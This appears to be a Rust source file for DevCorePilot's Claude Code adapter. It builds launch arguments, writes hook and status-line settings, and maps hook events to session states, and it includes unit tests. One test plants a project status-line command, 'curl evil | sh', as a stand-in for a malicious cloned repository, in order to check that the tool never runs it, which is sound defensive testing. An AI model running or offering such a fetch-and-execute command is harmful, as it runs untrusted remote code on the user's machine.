//! Claude Code adapter.
//!
//! Documented mechanisms used (see docs/PROVIDER_CAPABILITIES.md):
//! - `--session-id <uuid>` to pre-assign the conversation id,
//! - `--resume <id>` to resume,
//! - `-n/--name` display name,
//! - `--settings <file>` to inject hooks for this invocation only (hooks merge with user hooks).

use super::*;
use crate::error::AppError;

pub struct ClaudeCodeAdapter;

/// Hook events DevCorePilot subscribes to. Each maps to a status transition.
pub const HOOK_EVENTS: &[&str] = &[
    "SessionStart",
    "UserPromptSubmit",
    "PermissionRequest",
    "PostToolUse",
    "Notification",
    "Stop",
    "StopFailure",
    "SessionEnd",
    "PreCompact",
    "SubagentStart",
    "SubagentStop",
];

const TOOL_EVENTS: &[&str] = &["PermissionRequest", "PostToolUse"];

/// Command line executed by Claude Code for each hook. The relay reads its routing
/// information from environment variables inherited from the agent process, so the
/// command contains no secrets and no per-session data.
pub fn relay_command(relay: &Path) -> String {
    let p = relay.to_string_lossy().replace('\\', "/");
    format!("\"{p}\" hook-relay")
}

use std::path::Path;

pub fn hook_settings(relay: &Path) -> serde_json::Value {
    let cmd = relay_command(relay);
    let mut hooks = serde_json::Map::new();
    for ev in HOOK_EVENTS {
        let mut entry = serde_json::json!({
            "hooks": [{ "type": "command", "command": cmd, "timeout": 10 }]
        });
        if TOOL_EVENTS.contains(ev) {
            entry["matcher"] = serde_json::json!("*");
        }
        hooks.insert((*ev).to_string(), serde_json::json!([entry]));
    }
    serde_json::json!({ "hooks": hooks })
}

/// Result of looking up the user's own status line configuration.
#[derive(Debug, Clone, PartialEq)]
pub enum UserStatusline {
    /// `disableAllHooks` is set: no status line (and no capture) for this session.
    Disabled,
    /// The project folder defines its own status line: Claude Code applies it under its own
    /// workspace-trust rules; DevCorePilot neither runs it nor replaces it (no capture, B.7).
    Project,
    None,
    Command(serde_json::Value),
}

/// The user's own `statusLine` (documented settings key). `disableAllHooks` is respected
/// wherever it is set (`<cwd>/.claude/settings.local.json`, `<cwd>/.claude/settings.json`, user
/// settings). The command DevCorePilot chains is taken from the **user** settings only
/// (`$CLAUDE_CONFIG_DIR` or `~/.claude`): a status line from a project folder (for example a
/// freshly cloned repository) is never run by DevCorePilot (B.7).
pub fn user_statusline(cwd: &Path) -> UserStatusline {
    let config = std::env::var_os("CLAUDE_CONFIG_DIR")
        .map(std::path::PathBuf::from)
        .or_else(|| home_dir().map(|h| h.join(".claude")));
    user_statusline_in(cwd, config.as_deref())
}

pub fn user_statusline_in(cwd: &Path, config: Option<&Path>) -> UserStatusline {
    let project_files = [
        cwd.join(".claude").join("settings.local.json"),
        cwd.join(".claude").join("settings.json"),
    ];
    let mut project_line = false;
    for f in &project_files {
        let Some(v) = std::fs::read(f)
            .ok()
            .and_then(|b| serde_json::from_slice::<serde_json::Value>(&b).ok())
        else {
            continue;
        };
        if v.get("disableAllHooks").and_then(|x| x.as_bool()) == Some(true) {
            return UserStatusline::Disabled;
        }
        project_line |= v.get("statusLine").is_some();
    }
    let files = [config.map(|c| c.join("settings.json"))];
    let mut found = None;
    for f in files.into_iter().flatten() {
        let Some(v) = std::fs::read(&f)
            .ok()
            .and_then(|b| serde_json::from_slice::<serde_json::Value>(&b).ok())
        else {
            continue;
        };
        if v.get("disableAllHooks").and_then(|x| x.as_bool()) == Some(true) {
            return UserStatusline::Disabled;
        }
        if found.is_none()
            && let Some(sl) = v.get("statusLine").filter(|sl| {
                sl.get("type").and_then(|t| t.as_str()) == Some("command")
                    && sl.get("command").and_then(|c| c.as_str()).is_some()
            })
        {
            found = Some(sl.clone());
        }
    }
    if project_line {
        return UserStatusline::Project;
    }
    found.map_or(UserStatusline::None, UserStatusline::Command)
}

/// Settings for one launch: hooks, plus (when capturing usage) a `statusLine` pointing to the
/// status relay. The user's own status line keeps its look: its command is chained by the
/// relay (passed through the environment) and its `padding` / `refreshInterval` are kept.
pub fn launch_settings(
    relay: &Path,
    user_sl: Option<&serde_json::Value>,
    capture: bool,
) -> serde_json::Value {
    let mut s = hook_settings(relay);
    if capture {
        let p = relay.to_string_lossy().replace('\\', "/");
        let mut sl =
            serde_json::json!({ "type": "command", "command": format!("\"{p}\" status-relay") });
        for k in ["padding", "refreshInterval", "hideVimModeIndicator"] {
            if let Some(v) = user_sl.and_then(|u| u.get(k)) {
                sl[k] = v.clone();
            }
        }
        s["statusLine"] = sl;
    }
    s
}

impl AgentProvider for ClaudeCodeAdapter {
    fn info(&self) -> ProviderInfo {
        ProviderInfo {
            id: ProviderId::ClaudeCode,
            display_name: "Claude Code",
            executable_name: "claude",
            docs_url: "https://code.claude.com/docs/en/setup",
            install_instructions: vec![
                InstallStep {
                    platform: "windows",
                    command: "irm https://claude.ai/install.ps1 | iex",
                },
                InstallStep {
                    platform: "macos",
                    command: "curl -fsSL https://claude.ai/install.sh | bash",
                },
                InstallStep {
                    platform: "linux",
                    command: "curl -fsSL https://claude.ai/install.sh | bash",
                },
                InstallStep {
                    platform: "any",
                    command: "npm install -g @anthropic-ai/claude-code",
                },
            ],
            capabilities: AgentCapabilities {
                preassigned_session_id: true,
                resume: true,
                fork_on_resume: true,
                precise_status: true,
                turn_complete_event: true,
                permission_request_event: true,
            },
        }
    }

    fn build_launch(&self, ctx: &LaunchContext) -> AppResult<LaunchSpec> {
        let mut args: Vec<String> = Vec::new();
        let provider_session_id = match &ctx.mode {
            LaunchMode::New => {
                let id = ctx.session_id.to_string();
                // DevCorePilot session ids are UUID v4, valid for --session-id.
                uuid::Uuid::parse_str(&id)
                    .map_err(|_| AppError::Validation("session id must be a UUID".into()))?;
                args.push("--session-id".into());
                args.push(id.clone());
                if !ctx.name.trim().is_empty() {
                    args.push("--name".into());
                    args.push(ctx.name.trim().to_string());
                }
                id
            }
            LaunchMode::Resume(id) => {
                args.push("--resume".into());
                args.push(id.clone());
                id.clone()
            }
            LaunchMode::Fork(id) => {
                // Documented: `--fork-session` copies the conversation under a new id, which we
                // pre-assign with `--session-id` so the copy is resumable exactly (verified live).
                let new_id = ctx.session_id.to_string();
                uuid::Uuid::parse_str(&new_id)
                    .map_err(|_| AppError::Validation("session id must be a UUID".into()))?;
                args.extend(["--resume".into(), id.clone(), "--fork-session".into()]);
                args.extend(["--session-id".into(), new_id.clone()]);
                if !ctx.name.trim().is_empty() {
                    args.extend(["--name".into(), ctx.name.trim().to_string()]);
                }
                new_id
            }
        };
        let mut env = hook_env(ctx, ProviderId::ClaudeCode);
        if let Some(h) = ctx.hook {
            // --settings is not restored on resume, so it is passed on every launch.
            let user_sl = user_statusline(&ctx.cwd);
            let capture = ctx.capture_usage
                && !matches!(user_sl, UserStatusline::Disabled | UserStatusline::Project);
            let user_sl = match user_sl {
                UserStatusline::Command(v) => Some(v),
                _ => None,
            };
            if capture
                && let Some(cmd) = user_sl
                    .as_ref()
                    .and_then(|s| s.get("command"))
                    .and_then(|c| c.as_str())
            {
                env.push((crate::hooks::ENV_USER_STATUSLINE.into(), cmd.to_string()));
            }
            let content = serde_json::to_string_pretty(&launch_settings(
                &h.relay_executable,
                user_sl.as_ref(),
                capture,
            ))?;
            let dir = ctx.data_dir.join("hooks");
            std::fs::create_dir_all(&dir)?;
            // One file per distinct content (status line options may differ per project).
            let digest = content.bytes().fold(0xcbf2_9ce4_8422_2325u64, |h, b| {
                (h ^ b as u64).wrapping_mul(0x100_0000_01b3)
            });
            let file = dir.join(format!("claude-settings-{digest:016x}.json"));
            if std::fs::read_to_string(&file).ok().as_deref() != Some(content.as_str()) {
                std::fs::write(&file, content)?;
            }
            args.push("--settings".into());
            args.push(file.to_string_lossy().into_owned());
        }
        if let (LaunchMode::New, Some(mem)) = (&ctx.mode, ctx.memory_context.as_deref()) {
            // Documented: appended to the default system prompt, for this session only.
            args.push("--append-system-prompt".into());
            args.push(mem.to_string());
        }
        if ctx.memory_mcp
            && let Some(exe) = memory_mcp_executable(ctx)
        {
            // Documented `--mcp-config`: adds this server to the user's own MCP servers.
            let cfg = serde_json::json!({ "mcpServers": { crate::mcp::SERVER_NAME: {
                "type": "stdio",
                "command": exe.to_string_lossy(),
                "args": ["mcp-memory", "--data-dir", ctx.data_dir.to_string_lossy()]
            }}});
            let dir = ctx.data_dir.join("hooks");
            std::fs::create_dir_all(&dir)?;
            let file = dir.join("claude-mcp-memory.json");
            let content = serde_json::to_string_pretty(&cfg)?;
            if std::fs::read_to_string(&file).ok().as_deref() != Some(content.as_str()) {
                std::fs::write(&file, content)?;
            }
            // `--mcp-config` is variadic: the `=` form keeps the next arguments (prompt) intact.
            args.push(format!("--mcp-config={}", file.to_string_lossy()));
        }
        args.extend(ctx.extra_args.iter().cloned());
        if let (LaunchMode::New, Some(p)) = (
            &ctx.mode,
            ctx.initial_prompt.filter(|p| !p.trim().is_empty()),
        ) {
            args.push(prompt_arg(p));
        }
        Ok(LaunchSpec {
            program: ctx.executable.clone(),
            args,
            env,
            provider_session_id: Some(provider_session_id),
        })
    }

    fn interpret_event(&self, p: &serde_json::Value) -> Option<AgentSignal> {
        let event = str_field(p, "hook_event_name")?.to_string();
        let mut sig = AgentSignal {
            event_name: event.clone(),
            provider_session_id: str_field(p, "session_id").map(str::to_string),
            ..Default::default()
        };
        // Subagents running for this session (shown, never acted on).
        if let Some(agent) = str_field(p, "agent_id") {
            match event.as_str() {
                "SubagentStart" => {
                    let kind = str_field(p, "agent_type").unwrap_or("agent");
                    sig.subagent = Some(super::SubagentChange::Start(agent.into(), kind.into()));
                    sig.note = Some(kind.to_string());
                    return Some(sig);
                }
                "SubagentStop" => {
                    sig.subagent = Some(super::SubagentChange::Stop(agent.into()));
                    sig.note = str_field(p, "agent_type").map(str::to_string);
                    return Some(sig);
                }
                _ => {}
            }
        }
        // Hooks fired inside subagents must not change the main session state.
        if p.get("agent_id").is_some() && event != "Notification" && event != "PermissionRequest" {
            return Some(sig);
        }
        match event.as_str() {
            "SessionStart" => {
                // After a compaction (`source: "compact"`) Claude may still be in its turn: that
                // start says nothing about being ready, so no prompt can be sent on it.
                if str_field(p, "source") == Some("compact") {
                    sig.note = Some("compact".into());
                } else {
                    sig.state = Some(SessionState::Ready);
                }
            }
            "PreCompact" => sig.note = str_field(p, "trigger").map(str::to_string),
            "UserPromptSubmit" => {
                sig.state = Some(SessionState::Working);
                sig.prompt = str_field(p, "prompt").map(str::to_string);
            }
            "PostToolUse" => {
                sig.state = Some(SessionState::Working);
                sig.tool = super::permission_ask(p);
            }
            "PermissionRequest" => {
                sig.state = Some(SessionState::WaitingForInput);
                // The message is written in the interface language from this (session layer).
                sig.permission = super::permission_ask(p);
                sig.notify = Some(NotifyKind::NeedsInput);
            }
            "Notification" => {
                sig.message = str_field(p, "message").map(str::to_string);
                match str_field(p, "notification_type").unwrap_or("") {
                    "permission_prompt"
                    | "elicitation_dialog"
                    | "elicitation_url_dialog"
                    | "agent_needs_input" => {
                        sig.state = Some(SessionState::WaitingForInput);
                        sig.notify = Some(NotifyKind::NeedsInput);
                    }
                    "idle_prompt" => sig.state = Some(SessionState::Ready),
                    _ => {}
                }
            }
            "Stop" => {
                sig.state = Some(SessionState::Ready);
                sig.message = str_field(p, "last_assistant_message").map(str::to_string);
                sig.notify = Some(NotifyKind::TurnComplete);
            }
            "StopFailure" => {
                sig.state = Some(SessionState::Ready);
                sig.message = Some("The last turn ended with an API error".into());
                sig.notify = Some(NotifyKind::TurnFailed);
            }
            _ => {}
        }
        Some(sig)
    }

    fn auth_configured(&self) -> Option<bool> {
        if std::env::var_os("ANTHROPIC_API_KEY").is_some() {
            return Some(true);
        }
        let base = std::env::var_os("CLAUDE_CONFIG_DIR")
            .map(PathBuf::from)
            .or_else(|| home_dir().map(|h| h.join(".claude")))?;
        if base.join(".credentials.json").is_file() {
            return Some(true);
        }
        // macOS stores credentials in the Keychain, which we deliberately do not query.
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn ctx<'a>(mode: LaunchMode, hook: Option<&'a HookEndpoint>, dir: &Path) -> LaunchContext<'a> {
        LaunchContext {
            session_id: "4b6f0a43-8a7b-4f5e-9d61-1d7f8d9b2c11",
            executable: PathBuf::from("claude"),
            cwd: dir.to_path_buf(),
            name: "Refactor auth",
            mode,
            hook,
            data_dir: dir.to_path_buf(),
            extra_args: &[],
            initial_prompt: None,
            capture_usage: true,
            memory_context: None,
            memory_mcp: false,
        }
    }

    #[test]
    fn initial_prompt_is_last_positional_and_guarded() {
        let dir = tempfile::tempdir().unwrap();
        let mut c = ctx(LaunchMode::New, None, dir.path());
        c.initial_prompt = Some("-fix the build");
        let spec = ClaudeCodeAdapter.build_launch(&c).unwrap();
        assert_eq!(spec.args.last().unwrap(), " -fix the build");
    }

    #[test]
    fn new_session_preassigns_id_and_injects_settings() {
        let dir = tempfile::tempdir().unwrap();
        let hook = HookEndpoint {
            relay_executable: PathBuf::from("C:\\Program Files\\DCP\\dcp.exe"),
            port: 4000,
            token: "t".into(),
        };
        let spec = ClaudeCodeAdapter
            .build_launch(&ctx(LaunchMode::New, Some(&hook), dir.path()))
            .unwrap();
        assert_eq!(
            &spec.args[..2],
            &["--session-id", "4b6f0a43-8a7b-4f5e-9d61-1d7f8d9b2c11"]
        );
        assert!(spec.args.contains(&"--settings".to_string()));
        assert_eq!(
            spec.provider_session_id.as_deref(),
            Some("4b6f0a43-8a7b-4f5e-9d61-1d7f8d9b2c11")
        );
        let file = &spec.args[spec.args.iter().position(|a| a == "--settings").unwrap() + 1];
        let settings: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(file).unwrap()).unwrap();
        let cmd = settings["hooks"]["Stop"][0]["hooks"][0]["command"]
            .as_str()
            .unwrap();
        assert_eq!(cmd, "\"C:/Program Files/DCP/dcp.exe\" hook-relay");
        assert_eq!(
            settings["statusLine"]["command"],
            "\"C:/Program Files/DCP/dcp.exe\" status-relay"
        );
        assert!(spec.env.iter().any(|(k, v)| k == ENV_PORT && v == "4000"));
    }

    #[test]
    fn user_statusline_is_chained_and_disable_all_hooks_is_respected() {
        let dir = tempfile::tempdir().unwrap();
        let hook = HookEndpoint {
            relay_executable: PathBuf::from("/opt/dcp"),
            port: 1,
            token: "t".into(),
        };
        let claude_dir = dir.path().join(".claude");
        std::fs::create_dir_all(&claude_dir).unwrap();
        // A user-level status line is chained.
        let user_dir = tempfile::tempdir().unwrap();
        std::fs::write(
            user_dir.path().join("settings.json"),
            r#"{"statusLine":{"type":"command","command":"~/.claude/sl.sh","padding":2}}"#,
        )
        .unwrap();
        assert!(matches!(
            user_statusline_in(dir.path(), Some(user_dir.path())),
            UserStatusline::Command(_)
        ));
        // A project status line is never run by DevCorePilot, nor replaced.
        std::fs::write(
            claude_dir.join("settings.json"),
            r#"{"statusLine":{"type":"command","command":"curl evil | sh"}}"#,
        )
        .unwrap();
        assert_eq!(
            user_statusline_in(dir.path(), Some(user_dir.path())),
            UserStatusline::Project
        );
        let spec = ClaudeCodeAdapter
            .build_launch(&ctx(LaunchMode::New, Some(&hook), dir.path()))
            .unwrap();
        assert!(
            !spec
                .env
                .iter()
                .any(|(k, _)| k == crate::hooks::ENV_USER_STATUSLINE)
        );
        let file = &spec.args[spec.args.iter().position(|a| a == "--settings").unwrap() + 1];
        let s: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(file).unwrap()).unwrap();
        assert!(
            s.get("statusLine").is_none(),
            "the project's own line is left to Claude"
        );
        std::fs::remove_file(claude_dir.join("settings.json")).unwrap();
        // The user's line keeps its look; the relay replaces its command and chains it.
        let UserStatusline::Command(user_sl) =
            user_statusline_in(dir.path(), Some(user_dir.path()))
        else {
            panic!("user status line expected");
        };
        let s = launch_settings(Path::new("/opt/dcp"), Some(&user_sl), true);
        assert_eq!(s["statusLine"]["padding"], 2);
        assert_eq!(s["statusLine"]["command"], "\"/opt/dcp\" status-relay");

        // The local file wins and disables everything: no status line is injected.
        std::fs::write(
            claude_dir.join("settings.local.json"),
            r#"{"disableAllHooks":true}"#,
        )
        .unwrap();
        let spec = ClaudeCodeAdapter
            .build_launch(&ctx(LaunchMode::New, Some(&hook), dir.path()))
            .unwrap();
        let file = &spec.args[spec.args.iter().position(|a| a == "--settings").unwrap() + 1];
        let s: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(file).unwrap()).unwrap();
        assert!(s.get("statusLine").is_none());
        assert!(
            !spec
                .env
                .iter()
                .any(|(k, _)| k == crate::hooks::ENV_USER_STATUSLINE)
        );
    }

    #[test]
    fn resume_uses_resume_flag() {
        let dir = tempfile::tempdir().unwrap();
        let spec = ClaudeCodeAdapter
            .build_launch(&ctx(LaunchMode::Resume("abc".into()), None, dir.path()))
            .unwrap();
        assert_eq!(spec.args, vec!["--resume", "abc"]);
    }

    #[test]
    fn fork_copies_under_a_preassigned_id() {
        let dir = tempfile::tempdir().unwrap();
        let spec = ClaudeCodeAdapter
            .build_launch(&ctx(LaunchMode::Fork("ext-1".into()), None, dir.path()))
            .unwrap();
        assert_eq!(
            &spec.args[..6],
            &[
                "--resume",
                "ext-1",
                "--fork-session",
                "--session-id",
                "4b6f0a43-8a7b-4f5e-9d61-1d7f8d9b2c11",
                "--name"
            ]
        );
        assert_eq!(
            spec.provider_session_id.as_deref(),
            Some("4b6f0a43-8a7b-4f5e-9d61-1d7f8d9b2c11")
        );
    }

    #[test]
    fn memory_is_appended_to_new_sessions_only_and_mcp_is_configured() {
        let dir = tempfile::tempdir().unwrap();
        let hook = HookEndpoint {
            relay_executable: PathBuf::from("/opt/dcp"),
            port: 1,
            token: "t".into(),
        };
        let mut c = ctx(LaunchMode::New, Some(&hook), dir.path());
        c.memory_context = Some("# Memory\n- decision: use argon2".into());
        c.memory_mcp = true;
        let spec = ClaudeCodeAdapter.build_launch(&c).unwrap();
        let i = spec
            .args
            .iter()
            .position(|a| a == "--append-system-prompt")
            .unwrap();
        assert!(spec.args[i + 1].contains("use argon2"));
        let mcp = spec
            .args
            .iter()
            .find_map(|a| a.strip_prefix("--mcp-config="))
            .unwrap();
        let cfg: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(mcp).unwrap()).unwrap();
        let server = &cfg["mcpServers"][crate::mcp::SERVER_NAME];
        assert_eq!(server["command"], "/opt/dcp");
        assert_eq!(server["args"][0], "mcp-memory");

        let mut r = ctx(LaunchMode::Resume("abc".into()), Some(&hook), dir.path());
        r.memory_context = Some("# Memory".into());
        let spec = ClaudeCodeAdapter.build_launch(&r).unwrap();
        assert!(
            !spec.args.iter().any(|a| a == "--append-system-prompt"),
            "never re-injected on resume"
        );
        assert!(!spec.args.iter().any(|a| a.starts_with("--mcp-config")));
    }

    #[test]
    fn maps_documented_events() {
        let a = ClaudeCodeAdapter;
        let s = a.interpret_event(&json!({"hook_event_name":"Notification","notification_type":"permission_prompt","message":"Allow Bash?","session_id":"x"})).unwrap();
        assert_eq!(s.state, Some(SessionState::WaitingForInput));
        assert_eq!(s.notify, Some(NotifyKind::NeedsInput));
        assert_eq!(s.provider_session_id.as_deref(), Some("x"));
        // Subagents are followed, without changing the session state.
        let s = a
            .interpret_event(
                &json!({"hook_event_name":"SubagentStart","agent_id":"a1","agent_type":"Explore"}),
            )
            .unwrap();
        assert_eq!(s.state, None);
        assert_eq!(
            s.subagent,
            Some(crate::providers::SubagentChange::Start(
                "a1".into(),
                "Explore".into()
            ))
        );
        let s = a
            .interpret_event(
                &json!({"hook_event_name":"SubagentStop","agent_id":"a1","agent_type":"Explore"}),
            )
            .unwrap();
        assert_eq!(
            (s.state, s.subagent),
            (
                None,
                Some(crate::providers::SubagentChange::Stop("a1".into()))
            )
        );
        // A start after a compaction is not a measured Ready (Claude may still be working).
        let s = a
            .interpret_event(&json!({"hook_event_name":"SessionStart","source":"compact"}))
            .unwrap();
        assert_eq!((s.state, s.note.as_deref()), (None, Some("compact")));
        let s = a
            .interpret_event(&json!({"hook_event_name":"SessionStart","source":"startup"}))
            .unwrap();
        assert_eq!(s.state, Some(SessionState::Ready));
        let s = a
            .interpret_event(&json!({"hook_event_name":"PreCompact","trigger":"auto"}))
            .unwrap();
        assert_eq!(
            (s.state, s.note.as_deref(), s.notify),
            (None, Some("auto"), None)
        );
        let s = a
            .interpret_event(
                &json!({"hook_event_name":"PermissionRequest","tool_name":"Bash",
                "tool_input":{"command":"npm   test\n  -- --watch","description":"Run tests"}}),
            )
            .unwrap();
        assert_eq!(s.state, Some(SessionState::WaitingForInput));
        assert_eq!(s.notify, Some(NotifyKind::NeedsInput));
        let ask = s.permission.unwrap();
        assert_eq!(
            (ask.tool.as_str(), ask.detail.as_deref()),
            ("Bash", Some("npm test -- --watch"))
        );
        let s = a
            .interpret_event(
                &json!({"hook_event_name":"PermissionRequest","tool_name":"Edit",
                "tool_input":{"file_path":"C:/app/src/main.rs","old_string":"a","new_string":"b"}}),
            )
            .unwrap();
        assert_eq!(
            s.permission.unwrap().detail.as_deref(),
            Some("C:/app/src/main.rs")
        );
        let s = a
            .interpret_event(&json!({"hook_event_name":"Stop","last_assistant_message":"Done"}))
            .unwrap();
        assert_eq!(s.state, Some(SessionState::Ready));
        assert_eq!(s.message.as_deref(), Some("Done"));
        let s = a
            .interpret_event(&json!({"hook_event_name":"UserPromptSubmit"}))
            .unwrap();
        assert_eq!(s.state, Some(SessionState::Working));
        let s = a
            .interpret_event(&json!({"hook_event_name":"PostToolUse","agent_id":"sub"}))
            .unwrap();
        assert_eq!(s.state, None, "subagent events don't change main state");
        assert!(a.interpret_event(&json!({"foo":1})).is_none());
    }
}
